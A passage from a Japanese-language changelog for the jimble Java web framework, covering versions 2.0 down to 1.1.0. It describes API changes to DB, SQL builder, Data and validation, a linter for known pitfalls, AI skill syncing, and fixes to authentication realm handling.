| **Data の取り出しは、読めない値で例外です**（D-195） | `getInt("x")` に `"abc"` が入っていると `DataConversionException`。**無いキーは 0 / false / null のまま**です。利用者の入力は先にバリデーションを通してください |
| **`validate(...)` は通らなければ 422 です**（D-196） | 一覧が欲しいところは `errors(...)` に。`required()` はキーごと送られなくても失敗します |
| **検査例外が減りました**（D-197） | 投げなくなったものを `catch (IOException e)` していると、コンパイルエラーになります。消してください |

### DB（D-193）

| | |
|---|---|
| **失敗は例外** | `select` / `selectList` / `insert` / `update` / `delete` / `execute` / `executeBatch` / `insertBatch` ほか。元の例外は `getCause()` から辿れます |
| **戻り値の型** | `select` / `selectCached` → `Optional<Data>`。`selectList` 系 → `null` を返さない（0件は空リスト）。`insert` → `void`（採番値は `insertKey`）。`execute` → `int`（件数）。`update` / `delete` → 件数（-1 は返らない） |
| **バッチ** | 空の入力は空リスト（1.x は `null`）。SQL が揃っていなければ `DB_998` |
| **消したもの** | `isError()` / `getError()` / `isDuplicateKeyError()`、`DBTransaction`、`beginTransaction` / `commit` / `commitEndTransaction` / `rollback` / `rollbackEndTransaction` / `endTransaction`。トランザクションは `db.begin()` / `db.transaction(...)` / `db.transactionResult(...)` だけです |
| **2.0 で非推奨にしたもの**（2.x で消します） | `selectOrThrow` / `selectListOrThrow`（`select` / `selectList` と同じ意味になった）、`insertNoReturnKey`、`DB.isBatchSuccess`、`RedisLockStatus.Failed` |
| **`DBUtil.load(...)` → `void`** | 繋がらなければ `SqlExecuteException`（`DB_007`）で起動が止まります |
| **`DBLock`** | `create` / `lock` → `void`。**`lock` をトランザクションの外で呼ぶと例外**（FOR UPDATE の鍵が文の終わりで外れ、何も守っていなかった）。create していないキーも例外 |
| **`RedisLock`** | `lock` は取れなければ `RedisLockException`（新しい非検査例外）。`tryLock` → `Optional<RedisLockResult>` |
| **`close()` は検査例外を投げない** | `DB` / `RedisLockResult` / `ResultSetFetcher` |
| **`@CheckReturnValue` を外したもの** | 戻り値を捨ててよくなった `insert` / `update` / `delete` / `execute` / `executeBatch` / `insertBatch` |
| **枠組みの中で捨てていた失敗** | DB のキャッシュ・キャッシュの無効化・バッチの履歴・マイグレーションは例外に。スケジューラの定期読み込みとバッチの中断確認は、ログを出して続けます |

### SQL を組む側（D-194）

| | |
|---|---|
| **`eq(null)` / `not(null)` は例外** | `is_null()` / `is_not_null()` を使います。`where(Data)` の空の値も同じです |
| **`where(Data)` に包まない Data は例外** | `"where"` キーが無いと、1.x は条件が付かずに**全件**でした（Select / Update / Delete）。空の Data は何もしません |
| **`set(Data)` / `value(Data)` に包まない行は例外** | 1.x は黙って何も入れませんでした。平らな行は `setRow` / `valueRow` |
| **文字列 `"now()"` の魔法を消しました** | ただの文字列として入ります。現在時刻は `Dsl.now()` |
| **消したもの** | 列の `subtract`（割り算を出していた）、`Dsl.and(w)` / `Dsl.or(w)`。`ISelect.divide` は抽象メソッドに |

### Data（D-195）

| | |
|---|---|
| **あるのに読めない値は `DataConversionException`** | `getInt` / `getLong` / `getDouble` / `getBigDecimal` / `getBoolean` / `getDate` / `getEnum` / `getValue` / `getData` / 一覧ほか。1.x は黙って 0 / false / null でした。`getBoolean` が読めるのは true / false / 1 / 0 だけです |
| **無いキーは 0 / false / null のまま** | キーが無い・`null`・空文字。既存のアプリの「無ければ 0」を頼った行を止めないためです |
| **型を変えて読んでも書き戻さない** | 1.x は読んだだけで JSON の出力が変わっていました。Optional 版の「無ければ空を作って入れる」は残しました |
| **壊れた JSON は `JsonParseException`** | `Data.fromJsonString` / `Dson.decodes`。空文字と `"null"` は `null` |
| **足したもの** | `getEnumOptional(key, 型)`、`readOnlyCopy()`、`Dson.decodeOrThrow` / `decodeTextOrThrow` |

### Web（D-196）

| | |
|---|---|
| **消したもの** | `Router.path(String)`、`Cookies.put(Cookie)`。`Request` は `Data` を継承しません（`bodyAll()` などから読みます） |
| **`validate(...)` → `void`** | 通らなければ `ValidationException`（422。新しい、`HttpException` の子）。枠組みが `{"validation": {項目: [メッセージ]}}` で返します。一覧は `errors(...)`。一覧の版 `errors(db, List)` / `validate(db, List)` を足しました |
| **`required()` / `empty()` はキーが無ければ失敗** | `insertRequired()` の規則は「登録のときだけ必須」のまま |
| **1.5 で警告だったものが例外に** | 返し方を2つ積む・送ったあとのヘッダと Cookie・`destroy()` のあとのセッションの変更・`paging()` のあとの `paging(50)` は `IllegalStateException`。読めない JSON の本文は 400（MCP は `PARSE_ERROR`） |
| **`session().data()` は読み取り専用の写し** | 1.x は書き換えても保存されませんでした。`session().put(...)` を使います |
| **`AbstractExecutor.cancel()` はそこで抜ける** | `ExecutorCanceled` を投げ、枠組みが受け止めて `onCancel` を呼びます。1.x は印を立てるだけで、あとの行も走りました |

### 検査例外（D-197）

| | |
|---|---|
| **`CodeException` は `RuntimeException` の子** | `catch (CodeException e)` はそのまま書けます |
| **非検査にしたもの** | `LoadingCache.get()` / `LoadingCacheMulti.get(k)`、`Convertor.convert`、`CsvReader` / `CsvWriter`、`XmlBuilder.build`、`IOUtil.copy` / `readLines`、`ValidationRule` / `IValidator`（`IOException` は `UncheckedIOException`、ほかは `CodeException` で包みます） |

### jimbleCheck（D-198）

| | |
|---|---|
| **J8xx と J9xx をいつも出します** | `--target=2.0` は受け付けて何もしません |
| **Optional で受け取る 2.0 の書き方は出しません** | J901（`select`）と J905（`tryLock`） |
| **J907 を足しました** | `session().data().put(...)` など（2.0 で例外） |
| **J809 を外しました** | 文として書く `validate(...)` が 2.0 の正しい書き方になったため。J906 からは `selectCached` / `selectListCached` を外しました（名前は変わりません） |

---

## 1.5.0（2026-09-28）

**AI が jimble を正しく使えるようにし、間違えやすい API を作り直し始めた版。**
AI 向けには、skill を古くしない・落とし穴を機械的に見つける・エラーから説明へ辿れる、の3つ（D-187〜D-189）。
あわせて、**黙って間違った SQL や成功扱いになっていたところを直し**（D-190）、**2.0 で残す書き方を先に足し**（D-191）、**2.0 へ移る道具（非推奨・jimbleCheck・移行の手引き・警告）を入れました**（D-192）。
既存の API は消していません。**黙って間違っていた書き方のいくつかが、例外になります**（下の「上げる前に見るところ」）。

### 上げる前に見るところ

| | |
|---|---|
| **例外になった書き方があります**（D-190） | 結合の無いところの `on()`、1つの条件の2つ目の比較、列に直接 `and/or`、`orderBy(Data)` の `asc/desc` 以外、`where(Data)` の `between` の数違い、`Dsl.and/or` に素の列。**どれも 1.4 までは違う SQL が黙って組み上がっていた書き方です** |
| **`DBTransaction` の入れ子で `DB_005` が出るようになります**（D-190） | 中で `rollback()` しているのに外で `commitEndTransaction()` していたコードは、これまで中の分もコミットされていました。外で `rollback()` してから続けるか、中で戻さないようにしてください |
| **Error Prone を使っているなら、戻り値を捨てた行がエラーになります**（D-191） | `@CheckReturnValue` を付けたためです。`db.update(...)` の戻り値を見ずに捨てているなら、`db.transaction(...)` の中に入れる（エラーがあれば確定しない）か、戻り値を見てください。本当に要らないなら `var unused = ...` |
| **非推奨の警告（`[removal]`）が出るようになります**（D-192） | `-Werror` でビルドしているなら落ちます。`./gradlew jimbleCheck` が同じ行を直し方つきで出すので、書き換えてください（[2.0 への移行](https://jimble.io/ja/migrate-2)）。すぐに直せないなら、そのメソッドに `@SuppressWarnings("removal")` |
| **ログに WARN が増えることがあります**（D-192） | 2.0 で例外になる書き方を、プロセスで1度だけ出します。どれも黙って効いていなかったものです |
| **`put(Cookie)` が非推奨になりました**（D-191） | `putSigned` か `putUnsigned` に置き換えてください。これまでの動き（署名しない）と同じなのは `putUnsigned` です |
| **四則演算を重ねた SQL の字面が変わります**（D-190） | 1つだけのときは変わりません（結果キャッシュの鍵もそのまま）。重ねていたものは、そもそも最初の1つしか効いていませんでした |
| **既存のアプリの skill は、1度 `--overwrite` で入れ替えてください** | これまでの `jimble new` は控えを書いていないので、`./gradlew jimbleSkills` だけでは「直したかどうか分からない」として触りません。skill を直していなければ `./gradlew jimbleSkills --overwrite`。アプリ固有の書き足しは先に `AGENTS.md` へ移してください |
| **JSON の配列の列の値の型が `JsonArrayList`（`ArrayList` の子）になります** | `List` / `ArrayList` として扱う分には何も変わりません。`getClass() == ArrayList.class` で比べていたら通らなくなります |

### 直したこと：黙って間違えていたところ（D-190）

どれも 1.4 までは**例外もログも出ずに**、違う SQL・違う件数・成功扱いになっていました。

| | |
|---|---|
| **`on(...)` が黙って消えていた** | `from` がまだ素のテーブルのとき、ON 句が捨てられていました。結合の無いところの `on()` は例外に、2度呼ぶと AND で足すようにしました（上書きしていました） |
| **比較を重ねると前のが消えていた** | `col.ge(1).le(9)` は `col <= 9` だけになっていました。1つの条件の2つ目の比較は例外です。範囲は `between`、別の条件は `and(...)` |
| **四則演算が最初の1つだけだった** | `col.plus(1).multiply(2)` は `col + ?` になり、2 は捨てられていました。書いた順に全部出します（2つ以上なら左から括弧） |
| **`null` を返していたもの** | 列に直接 `and(...)` / `or(...)`（例外にしました）、`Dsl.value(...)` の四則演算（組み立てるようにしました） |
| **`orderBy(Data)` の綴り違いが ASC** | `asc` / `desc` 以外は例外です |
| **`where(Data)` の `between` が条件ごと消えて全件** | 2つ揃わなければ例外です。Javadoc の `q` は誤りで、読むのは `where` です |
| **`selectListPerformance` が渡した builder を書き換えていた** | `simpleSql()` も呼ぶたびに PK 列を足していました。どちらも写しで組みます（`SelectBuilder.copy()` を足しました） |
| **件数の失敗が 0 件に化けていた** | `selectListWithRowCount*` の件数の SQL が失敗したら `list()` を `null` にします（`Performance` 版は応答ごと `null` を返していたのを揃えました）。文字列版は FROM を語として探し（`from_date` に当たっていました）、SELECT 句の `?` の分のパラメータを前から捨てます（WHERE に SELECT 句の値が入っていました） |
| **接続を取れないと `connection is null`** | プールの満杯も接続拒否も同じ NPE の文言でした。プールの言葉のまま `DB_999` に入ります |
| **結果の途中の失敗で「最後まで読んだ」** | 途中で接続が切れると結果が黙って途中までになっていました。例外にしました |
| **`DBUtil.healthCheck()` が例外で「健康」** | `false` を返します |
| **巻き戻しに成功しても `DB_002`** | 失敗した文のあとの `rollbackEndTransaction()` が古いエラーを投げ直していました。`commitEndTransaction()` では `DB_004` の説明を上書きしていました |
| **`DBTransaction` の入れ子で、中の `rollback()` が黙って何もしない** | 外がそのままコミットしていました。**中の rollback と commit せずの close は、外を巻き戻し専用にし、外の commit は `DB_005` で断ります**。合流の判定も begin のときに見直します（作ってから外が始まると、中が外を終わらせていました） |
| **流す版の `Dson.encodes` が失敗を握りつぶしていた** | `Response.send(Data)` の書き出しの失敗が、200 のまま本文が切れてログにも出ませんでした。ERROR（書き先の失敗は WARN）で出します |
| **`Response.send(File)` が無いファイルで 200 の空** | 404 の `HttpException` にしました |
| **`getObjectListOptional(key, 型)` が型を捨てていた** | 要素を変換します |
| **包み直しで元の例外を捨てていた** | `CodeException(Exception)` と `DBTransaction` の包み直しが cause を持ちます。`CodeException(code, message, cause)` を足しました |

### 直したこと（D-192）

| | |
|---|---|
| **`save()` のあとにセッションを変えると、黙って捨てていました** | `save()` は1リクエストに1回で、2度目は何もしなかったためです。**`Auth.login(...)` も中で `save()` するので、ログインの直後に入れた値が消えていました**。いまは変えたら「保存済み」を戻すので、もう一度 `save()` すれば保存され、呼ばなければ終わりに「save() が呼ばれていません」と警告が出ます |

### 足したこと（D-187 / D-188 / D-189）

| | |
|---|---|
| **`./gradlew jimbleSkills`：skill を、使っている jimble の版に揃えます**（D-187） | `jimble new` は skill を写して置くので、版を上げても**アプリの AI は古い説明を読み続けていました**。jimble のどのプラグインを当てても付くタスクで、`.claude/skills/` をそのプラグインの版（= アプリが使っている jimble の版）の skill に揃えます。**手で直した skill は上書きしません**（置いたときのハッシュを `.claude/jimble-skills.properties` に控え、同じものだけ入れ替えます）。控えの無いもの（これまでの `jimble new` で置いたもの）は `--overwrite` を付けたときだけ入れ替えます |
| **`jimble new` と `jimbleSkills` が `AGENTS.md` / `CLAUDE.md` を置きます**（D-187） | ツールをまたいで読まれる `AGENTS.md` に「skill を読む・推測しない・`jimbleCheck` で確かめる・アプリの決まりはここに書く」を書き、`CLAUDE.md` はそれを読み込むだけにしました。**あれば触りません** |
| **`./gradlew jimbleCheck`：既知の落とし穴を見つけます**（D-188） | **動かしても黙って間違えるもの**を、ソースと設定から見つけます（`request().getString`・`${?X}` のあとの書き直し・`DBUtil.load` のあとの `Migration.install`・`BatchTables.install` の呼び忘れ・`sync` と `add` の順番・種別のブロックと外側の guard・MQ の表の codegen・古い skill・トランザクションの空の catch）。見つけたものには**直し方と jimble.io の引き先**を付けます。誤検知は `// jimble-check:ignore J101` で消せます |
| **例外と警告に引き先を付けました**（D-189） | 設定の単位・見つからないキー・知らない環境・DB が読めていない・知らない db のキー・コミットしなかった（`DB_004`）・閉じ忘れのトランザクション・`cookie.secure`・ルートの確定後・ログインの種別・マイグレーションの失敗・バッチマスタの更新の失敗に、`詳しく: https://jimble.io/ja/〜.md` を付けました（Markdown のまま取れるページです） |
| **黙って間違えていた3つを、言うようにしました**（D-189） | (1) `Migration.install()` を `DBUtil.load(...)` のあとに呼ぶと WARN（そのままでは流れない）。(2) remember-me の Cookie が来ているのに `Remember.restore` より先に `Auth.guard` が走って 401 になったら、1度だけ WARN（`before` の順番の取り違え）。(3) JSON の**配列**の列を `getString` したら、1度だけ WARN（先頭の要素だけが返っている）。**どれも返り値・例外は変えていません** |

### 足したこと：2.0 の形を先に（D-191）

2.0 で残す書き方を、いまの書き方と並べて足しました。**いまの書き方は変えていません**（`put(Cookie)` だけ非推奨にしました）。

| | |
|---|---|
| **`db.transaction(tx -> …)` / `db.transactionResult(tx -> …)` / `try (Tx tx = db.begin())`** | 検査例外を投げないトランザクション。**`tx.commit()` は確定して終わります**（続けたいときは `tx.checkpoint()`）。commit せずに抜けたら巻き戻します。失敗は `TransactionException`（非検査。`getCode()` で `DB_004` / `DB_005` など）、中身の検査例外は `DB_006` に包みます。入れ子は外に合流し、中の失敗は外を巻き戻し専用にします |
| **`DuplicateKeyException` / `db.isDuplicateKeyError()`** | 一意制約に当たったことを型で分けます。`insertKey` と `...OrThrow` 系が投げます（`SqlExecuteException` の子）。戻り値で見る書き方でも `isDuplicateKeyError()` で見分けられます。あわせて、DB のエラー（`getError()`）が元の `SQLException` を cause に持つようになりました |
| **`Data.getInt(key, 既定値)`**（`getLong` / `getDouble` / `getBoolean` / `getString` も） | 既定値を返すのは**無い・`null`・空文字のときだけ**。読めない値（`"abc"`、int に `"1.5"`、桁あふれ、真偽に `"yes"`）は `DataConversionException` です。書き込みもしません |
| **`Router.path(パス, admin -> { … })`** | 配下のルーターを受け取って書く形。戻り値を受け取る `path(パス)` は、受け取り忘れると親に登録していました |
| **`ValidationRules.errors(...)` / `Validator.errors(...)`** | `validate(...)` と同じで、名前が中身を言っています（2.0 で `validate` は「失敗したら 422」に変わる予定） |
| **`Cookies.putSigned(cookie)` / `putUnsigned(cookie)`** | 属性を決めた `Cookie` を、署名するかどうかを名前で選んで書きます。**`put(Cookie)` は署名しないので非推奨にしました**（`put(名前, 値)` は署名するのに、名前から分からないため。2.0 で消します） |
| **`@CheckReturnValue`（`io.jimble.util.annotation`）** | 戻り値を捨てると効かないメソッドに付けました（DB の読み書き・`DBUtil.load`・ロック・`Column` の式・`Dsl`・`Table.inner/left/on`・`Router.path(パス)`・`Auth.attemptLogin`・`Csrf.isValid`・`validate` など）。**Error Prone と IntelliJ は、捨てた行を指摘します**（Error Prone ではエラーになります） |

### 足したこと（D-190）

| | |
|---|---|
| `Dsl.anyOf(...)` / `Dsl.allOf(...)` | 括弧でまとめる OR / AND。`Dsl.or(...)` は「直前と OR でつなぐ印」で、引数を書き換えます |
| `ISelect.divide(...)` | 割り算。**`subtract(...)` は名前違い（割り算を出す）なので非推奨**にしました。振る舞いは変えていません。2.0 で消します |
| `SelectBuilder.copy()` | 句の並びが別のリストになる写し |

### 2.0 への移行の道具（D-192）

| | |
|---|---|
| **2.0 で消すものを非推奨にしました**（`@Deprecated(forRemoval = true)`） | `DBTransaction`、`DB.beginTransaction` / `commit` / `commitEndTransaction` / `rollback` / `rollbackEndTransaction` / `endTransaction`、`Router.path(パス)`、`Dsl.or` / `Dsl.and`、`Column.and` / `or`、`request().getString` などの `Request` を `Data` として読む4つ（ほかに D-190 の `subtract`、D-191 の `Cookies.put(Cookie)`）。**置き換え先が 1.5 にあるものだけ**です——`selectOrThrow` や `insertNoReturnKey` は 1.5 ではいちばん正しい書き方なので、非推奨にするのは 2.0 です |
| **`./gradlew jimbleCheck` が移行する行を出します** | 1.5 で置き換え先があるもの（J801〜J810）はいつも、2.0 で型や意味が変わるもの（J901〜J906）は `--target=2.0` のときだけ出します。どれも WARN で、直し方と `migrate-2.md` への引き先つきです |
| **[2.0 への移行](https://jimble.io/ja/migrate-2)（日英）を足しました** | 旧→新の対応表・2.0 で変わるもの・1.5 で出るようになった警告 |
| **`UpdateBuilder.setRow(Data)` / `InsertBuilder.valueRow(Data)`** | 平らな行（列名 → 値）で入れます。包む形も `"now()"` の変換も無く、入れ子の行（結果の Data）を渡すと例外です |
| **2.0 で例外になる書き方を、1度だけ警告します**（呼び出し元の行つき） | `eq(null)` / `not(null)`（`where(Data)` の空の値も）・`set(Data)` / `value(Data)` に包まない行・文字列 `"now()"` の変換・返し方を2つ以上積んだ（`json` と `redirect` など）・送ったあとのヘッダと Cookie・壊れた JSON の本文・`paging()` のあとの `paging(50)`・`request().getString(...)`・キーが無い `required()`・`destroy()` のあとのセッションの変更 |

---

## 1.4.2（2026-09-28）

**skill だけを直した版。**コードは変えていません（`jimble new` が置く skill と、CLI に入る skill が新しくなります）。

### 直したこと（skill）

| | |
|---|---|
| **skill に落とし穴を足しました**（`jimble new` が置く skill・CLI に入るもの） | JSON の列は読んだ時点で `Data` / `List` になっていて、配列の列を `getString` すると先頭の要素だけが返る（文字のまま欲しいなら `CAST(列 AS CHAR)` / `列::text`）／一番外が配列の JSON は `Dson.decodes(json, List.class)` で読む（`Data.class` だと添字がキーの Data になる）／`mq_scheduler` などの MQ の表は codegen が外さないので `codegen.exclude_tables` に完全一致で書く／バッチのテーブルはマイグレーションではなく `BatchTables.install(db)` が作る（呼び忘れても落ちない） |

---

## 1.4.1（2026-09-27）

**文書と skill だけを直した版。**コードは変えていません（`jimble new` が置く skill と、CLI に入る skill が新しくなります）。

### 直したこと（文書と skill）

| | |
|---|---|
| **静的配信の設定例が、そのまま書くと起動時に落ちる値でした** | `assets.md`（日英）の例が `max_age = 0` / `immutable_max_age = 31536000` と**素の数値**でした。時間は単位を書かないと起動時に落ちます（D-159）。`0s` / `365d` に直しました |
| **skill に落とし穴を6つ足しました**（`jimble new` が置く skill・CLI に入るもの） | 文字列の SQL の結果はネストしない（結合すると同じ名前の列が黙って上書きされる）／`DBTransaction` は検査例外を投げる／`Migration.install()` の戻り値は「登録したか」で流れたかではない／`Data.put` は `Data` を返さない／秘密の設定は2行組で書く（1行・`?` なし・順番違い・環境別ファイルでの書き直し）／`AssetHandler` は `.js` などを拡張子だけで1年キャッシュさせる |

---

## 1.4.0（2026-09-27）

**同じブラウザで、種別の違うログインを同時に持てるようにした版。**既存の API は変えていません（足しただけです）。
ルートに種別を付けなければ、これまでどおりに動きます。

### 足したこと（D-185）

| | |
|---|---|
| **ログインの種別（`Auth.REALM`）でセッションの置き場所を分けられるようになりました** | 運用者の画面と利用者の管理画面を持つアプリで、<b>同じブラウザで両方にログインすると、後からログインしたほうが前のログインを上書きしていました</b>（セッションの中のログインの置き場所が 1 つだけ）。ログアウトもセッションを丸ごと捨てるので、<b>片方から出るともう片方も切れました</b>。いまはブロックに `attribute(Auth.REALM, "operator")` を付けると、`Auth.login` / `principal` / `guard` / `fullyAuthenticated` / `logout` と二要素認証の途中の状態（`Mfa.pending` / `isPending` / `complete`）が<b>いまのルートの種別で読み書きします</b>。種別を付けたルートの `Auth.logout` は<b>その種別だけ</b>を終え、ほかの種別が残っていればセッション ID を振り直して保ちます（残っていなければ丸ごと捨てます）。種別を渡す `Auth.login(context, principal, realm)` / `principal(context, realm)` / `fullyAuthenticated(context, realm)` / `logout(context, realm)` と、すべてから出る `Auth.logoutAll` も足しました |
| **remember-me の種別がルートの種別と違えば、覚えずに止めます** | 種別を付けたルートの `Auth.logout` は同じ名前の種別の記憶だけを消すので、名前が違うと<b>ログアウトしても記憶が残ります</b>。`Remember.issue` の種別がルートの `Auth.REALM` と違えば `IllegalStateException` を投げます（ログインのときに気づきます）。**`Remember.restore` は、種別が違えば何もしません**——アプリ全体に置いた `before(Remember.restore(...))` がそのまま置いておけます（種別を付けたブロックには、同じ名前の `restore` と `Auth::guard` をブロックの中に置きます。アプリ全体の guard はブロックの `restore` より先に走ります） |

### 上げる前に見るところ

| | |
|---|---|
| **種別を付けなければ、これまでどおりです** | セッションの中の鍵（`__auth_id` など）も、ログアウトで丸ごと捨てる動きも変わりません。上げる前のセッションもそのまま読めます |
| **種別を付けるなら、ログインの入口・コードの口・ログアウトも同じブロックに** | 別のブロックに置くと、ログインした先と読みに行く先が食い違って 401 になります（閉じる側に倒れます） |
| **`Mfa.complete` は、途中の人を預けたルートと同じ種別のルートで呼ぶ** | 途中の状態の置き場所も種別ごとに分かれたので、別の種別のルートからは「途中の人がいない」に見えます |

---

## 1.3.0（2026-09-27）

**ログインの種別（realm）を、二要素認証と remember-me に足した版。**あわせて、MCP を Claude Code から使えなかったのを直しました。
既存の API は変えていません（足しただけです）。種別を渡さなければ、これまでどおりに動きます。

### 直したこと（D-184）

| | |
|---|---|
| **MCP：Claude Code から繋ぐと、ツールが1つも使えませんでした** | 2026-07-28 では `tools/list` / `prompts/list` / `resources/list` / `resources/read` の結果に **`ttlMs` と `cacheScope` が必須**ですが、jimble は付けていませんでした。Claude Code は必須項目の欠けた一覧を捨てるので、「tools fetch failed」になっていました。いまは **`ttlMs: 0` と `cacheScope: "private"`** を付けます（HTTP と stdio の両方）。`McpResource.toContents` を差し替えて自分で入れた値は、そのまま返します |

### 足したこと（D-182 / D-183）

| | |
|---|---|
| **二要素認証に種別（realm）を渡せるようになりました** | 運用者の画面と利用者の管理画面のように**別々の表から引く ID** があると、`staff.id = 1` と `member.id = 1` が**同じ「利用者 1」**として扱われていました。片方が登録すると**もう片方の秘密鍵を上書きし**（相手の認証アプリが黙って使えなくなります）、**片方のコードでもう片方のログインが通りました**。いまは `Mfa.isActive("operator", id)` / `Mfa.pending(context, principal, "operator")` / `Mfa.enroll("operator", id, 名前)` / `activate` / `verify` / `disable` / `remainingRecoveryCodes` に種別を渡せます。**`complete()` は `pending` で預けた種別で確かめます**（コードを受け取る側に種別を選ばせません）。OIDC は `Oidc.callback(名前, 関数, 画面, 種別)` です。総当たりの数えも種別ごとです。種別に使えるのは英数字・`_`・`-` の 64 文字までです |
| **ログインしたままにする（remember-me）にも種別を渡せるようになりました**（D-183） | 記憶は利用者 ID だけで持ち、Cookie の名前も1つだったので、**運用者として覚えた Cookie が、利用者の画面で「同じ ID の利用者」として思い出されました**——パスワードを入れずに別の人として入れました。いまは `Remember.restore("operator", 関数)` / `Remember.issue(context, principal, "operator")` / `Remember.forgetAll("operator", id)` に種別を渡せます。**Cookie の名前が種別ごとに分かれ**（`remember_operator`）、**思い出すときは記憶の種別も見ます**（名前を取り違えても別の種別としては入れません）。`forgetAll` と盗用の検知で消えるのは、その種別のその人の記憶だけです。**`Auth.logout` は、種別なしと、アプリが使っている種別の記憶をすべて消します** |

### 上げる前に見るところ

| | |
|---|---|
| **種別を渡さなければ、これまでどおりです** | 種別を入れる前に登録した人は「種別なし」になり、**同じコードで入れます**。ロックアウトの数えの単位も変えていません |
| **remember-me も種別を渡さなければ、これまでどおりです** | Cookie の名前（`auth.remember.cookie_name`）も変わらず、上げる前の記憶で上げたあとも入れます。`forgetAll(id)` が消すのは種別なしの記憶だけです |
| **`auth_remember` にも列が1本増えます** | 最初に使ったときに枠組みが `realm` 列を足します。**表を変えられなかったときは、ログインを覚えずに先へ進みます**（ログインそのものは通します。エラーログが出ます）。ただし `forgetAll` は**投げます**（消えたつもりにさせないため） |
| **`auth_mfa` / `auth_mfa_recovery` に列が1本増えます** | 二要素認証を最初に使ったときに、枠組みが `realm` 列を足して主キーを張り直します（`ALTER TABLE`）。**DB の利用者に表を変える権限が要ります**。行の数だけ時間がかかりますが、二要素認証の表は人数ぶんしか行がありません |

---

## 1.2.1（2026-09-26）

**ストリームで返す2つの道を直した版。**API は変えていません。

### 直したこと（D-181）

| | |
|---|---|
| **`send(InputStream)` / `stream(...)` が、最後まで溜めてから送っていました** | 中で写すだけで一度も flush しなかったので、helidon の出力はバッファが一杯になるか閉じるまで出ていきませんでした。ファイルなら困りませんが、**別のサーバーのストリーミング応答をそのまま中継すると、最後の1バイトが来るまで相手に何も届きません**でした（Claude API の中継で見つかりました）。いまは**続きがまだ届いていないとき（`available()` が 0）に、そこまでを送り出します**。ファイルのように手元にそろっているものは、これまでどおりまとめて書きます |
| **`outputStream()` が `code(...)` の状態コードを付けていませんでした** | 状態コードは**いつも 200** でした。あわせて、**`cookies()` に積んだ Cookie と既定の `Cache-Control: no-store` も付いていません**でした。`sse()` はここを通るので、**SSE の前に積んだ Cookie（セッションの延長など）も届いていません**でした。いまは呼んだ時点でほかの送り方と同じものを付けます。204 / 205 / 304 のときは、ステータスとヘッダだけを送り、書かれたものは捨てて WARN を出します（D-179 と同じ扱い） |

**上げる前に見るところ:** `outputStream()` の前に `code(...)` を書いていたなら、**これからはその状態コードで返ります**（これまでは 200）。
`outputStream()` で返す CSV などにも `Cache-Control: no-store` が付きます（自分で決めていれば上書きしません）。

---

## 1.2.0（2026-09-25）

**足したものが2つと、直したものが2つの版。**
既存の API は1つも変えていません。ただし**挙動が変わるところが3つある**ので、
パッチ（1.1.1）ではなくマイナーにしました（1.1.0 と同じ決め方です）。

### 上げる前に見るところ

| | |
|---|---|
| **自分自身へのリダイレクトが 500 になります**（D-177） | これまでは 302 を返し、ブラウザが同じ URL を取りに来て止まりませんでした（最後はブラウザが「リダイレクトが多すぎます」で諦めます）。いまは `RedirectLoopException` が `error(...)` に渡ります。GET / HEAD だけで、`POST /login` → `/login`（PRG）は止めません |
| **jar のディレクトリに `RUNNING_PID_{ポート}` ができます**（D-177） | 書けないディレクトリ（読み取り専用のコンテナなど）では起動のたびに warn が1行出ますが、待ち受けは続けます。ディレクトリを丸ごと同期・退避するスクリプトがあるなら、このファイルが混ざります |
| **204 / 205 / 304 に積んだ本文は捨てられます**（D-179） | これまでは 500 でした。捨てたときは WARN が出るので、出たら本文か状態コードのどちらかを直してください |
| **依存を上げました** | helidon 4.5.5 / logback 1.6.3 / slf4j 2.0.19 / caffeine 3.3.0 / OpenTelemetry 1.66.0 / jspecify 1.0.1。**logback はマイナーが上がっています**（1.5 → 1.6）。アプリの `logback.xml` を読むのはこの版です |

### 足したこと（D-177）

| | |
|---|---|
| **`redirect()` が自分自身へ戻るなら `RedirectLoopException`（500）を投げる** | 飛び先が、いま処理しているリクエストと同じ URL（scheme・host・port・パス・クエリが同じ）のとき。そのまま返すとブラウザが同じ URL を取りに来て、同じ処理が同じ飛び先を返す——止まりません。例外は他と同じく `error(...)` に渡るので、画面へ飛ばすか JSON を返すかはそちらで決めます。<br><br>見るのは **GET / HEAD のときだけ**で、`POST /login` から `/login` へ戻す（PRG）は止めません。見つけられるのは**自分自身へ戻る1段だけ**で、`/a → /b → /a` のように別のリクエストをまたぐものは分かりません |
| **起動すると jar のディレクトリに `RUNNING_PID_{ポート}` を置く** | 中身はプロセス ID です。`stop()` が済むと消えます（SIGTERM でも消えます）。`kill $(cat RUNNING_PID_8080)` で止められ、ファイルの有無で「動いているか」が分かります。<br><br>**jar から動いていないとき（`jimbleRun`・テスト）は置きません。**前回の印が残っていたら warn を出して上書きし、書けなくても warn だけで待ち受けは続けます——印は補助で、待ち受けそのものではないからです |

### 直したこと（D-179 / D-180）

| | |
|---|---|
| **`code(204).send()` が 500 になることがありました** | `json(...)` を積んでから 204 / 205 / 304 を返すと、helidon が本文を書けずに **500** を返していました（204 / 205 / 304 は HTTP の決まりで本文を持てません）。**何も積んでいなくても、`Accept: application/json` を付けてくる相手には同じく 500** でした——`send()` は JSON を求められると `{}` を返すので、fetch() のような相手に `code(204).send()` を返すと 204 に `{}` を書こうとして落ちていました。ブラウザで開くと通り、画面の JavaScript から呼ぶと落ちる形です。いまは**本文を捨てて、ステータスとヘッダだけを返します**（Set-Cookie は届きます）。本文を捨てたときは WARN を出します（中身は出しません）。空の本文や、何も積んでいないときは出しません |
| **ドキュメントどおり `-Djimble.env=dbtest` にすると「知らない環境です」と警告されていました**（D-180） | [テスト](https://jimble.io/ja/testing)は DB のテストに `dbtest` という名前を勧めているのに、表（local / staging / production と略記）に無いというだけで警告していました。**`application.<名前>.conf` があれば、自分で付けた名前として黙って通すようにしました。**打ち間違い（`producton` など）はその綴りのファイルが無いので、これまでどおり警告します。警告の文面に、探したファイル名と「置けば出なくなる」ことを足しました。判定（`isLocal()` など）はこれまでどおりどれにも当たりません |

---

## 1.1.0（2026-09-13）

**1.0 の宿題を片付けた版。**

> **上げるだけで大丈夫です。**
> 足したものはすべて「足しただけ」で、**既存の戻り値も型も変えていません**——
> いまのコードは1行も直す必要がありません（[版と互換性](https://jimble.io/ja/versioning)）。
> **挙動が変わるのは `Table` / `Column` の `equals` の1つだけ**です（下の「変わったこと」）。

### 足したこと（D-176）

| | |
|---|---|
